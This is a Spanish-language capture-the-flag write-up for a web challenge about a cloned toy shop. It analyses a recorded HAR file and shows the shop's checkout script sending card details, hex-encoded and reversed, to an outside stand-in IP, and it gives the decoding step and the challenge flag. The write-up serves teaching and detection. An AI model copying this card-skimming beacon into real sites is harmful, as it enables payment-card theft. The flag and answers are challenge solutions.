# Reto 3 — La juguetería clonada (Web, Muy fácil)

**Flag:** `TH{la_tienda_clonada_robaba_tarjetas_49}`
**Pieza:** Pieza 03/24 — `a` (para el rompecabezas del 24 de diciembre)

## Enunciado (resumen)

Apareció una "tienda oficial" clonada del taller (`tienda-tallerdesanta.lat`)
vendiendo juguetes de madera. Un chico de sistemas hizo una compra de prueba
con una tarjeta de mentira mientras grababa la navegación. Hay que determinar
a quién llegan los datos al tocar "Pagar", en qué forma viajan y si el atacante
dejó algún recado para su jefe. Archivo: `visita_tienda.har`.

Pista: *"Mirá a quién le habla la tienda al pagar."*

## Análisis

El HAR tiene 6 entradas. Las dos relevantes son las dos últimas:

| # | Método | URL | Status |
|---|--------|-----|--------|
| 4 | POST | `https://tienda-tallerdesanta.lat/api/pedido` | 200 |
| 5 | POST | `http://198.51.100.77/c` | 204 |

1. **Checkout legítimo (aparente):** `POST /api/pedido` con
   `Content-Type: application/json` y body
   `{"nombre":"SLOTY PEREZOSO","tarjeta":"4111111111111111","vence":"12/29","cvv":"123"}`
   → responde `{"estado":"ok","pedido":"TS-24017"}`. Es la tienda "oficial".

2. **El canal real:** inmediatamente después, el `checkout.min.js` hace un
   segundo POST a un **IP sin TLS** fuera del dominio:
   `http://198.51.100.77/c` (IANA-dirección de documentación — host ficticio
   del reto) con `Content-Type: text/plain;charset=UTF-8` y un body en **hex**.

### Decodificación del exfiltrado

El body hex, decodificado a bytes, es el JSON original **invertido carácter a
carácter**:

```python
bytes.fromhex(body).decode()[::-1]
```

```json
{
  "nombre": "SLOTY PEREZOSO",
  "tarjeta": "4111111111111111",
  "vence": "12/29",
  "cvv": "123",
  "kit": "TH{la_tienda_clonada_robaba_tarjetas_49}",
  "pieza": "Pieza 03/24: a",
  "nota": "para el jefe peludo"
}
```

## Respuesta a las preguntas del enunciado

- **¿A quién le llegan los datos?** A `198.51.100.77` (puerto 80, texto plano),
  no al servidor de la tienda. El checkout clonado es sólo la cara visible.
- **¿En qué forma viajan?** Hex del JSON invertido, en `text/plain` — ofuscación
  básica para evadir alertas por patrones de tarjetas/PAN en texto plano.
- **¿Dejó algún recado para su jefe?** Sí: `"nota": "para el jefe peludo"` y la
  pieza del rompecabezas: `"pieza": "Pieza 03/24: a"`.

## Reproducción

```sh
python3 03-la-jugueteria-clonada/solve.py            # usa ~/Downloads/visita_tienda.har
python3 03-la-jugueteria-clonada/solve.py ruta/al/archivo.har
```

`solve.py` localiza el POST al host exfiltrador, decodifica hex + inversión,
parsea el JSON e imprime `kit` (la flag). Sale con código 0.

## Causa raíz

El script de checkout (`checkout.min.js`) incluye un beacon que reenvía el
payload completo de la tarjeta a un tercero por HTTP plano. Detección: revisar
siempre las peticiones salientes de un form de pago (HAR) antes de confiar en
un dominio "oficial" recién aparecido.
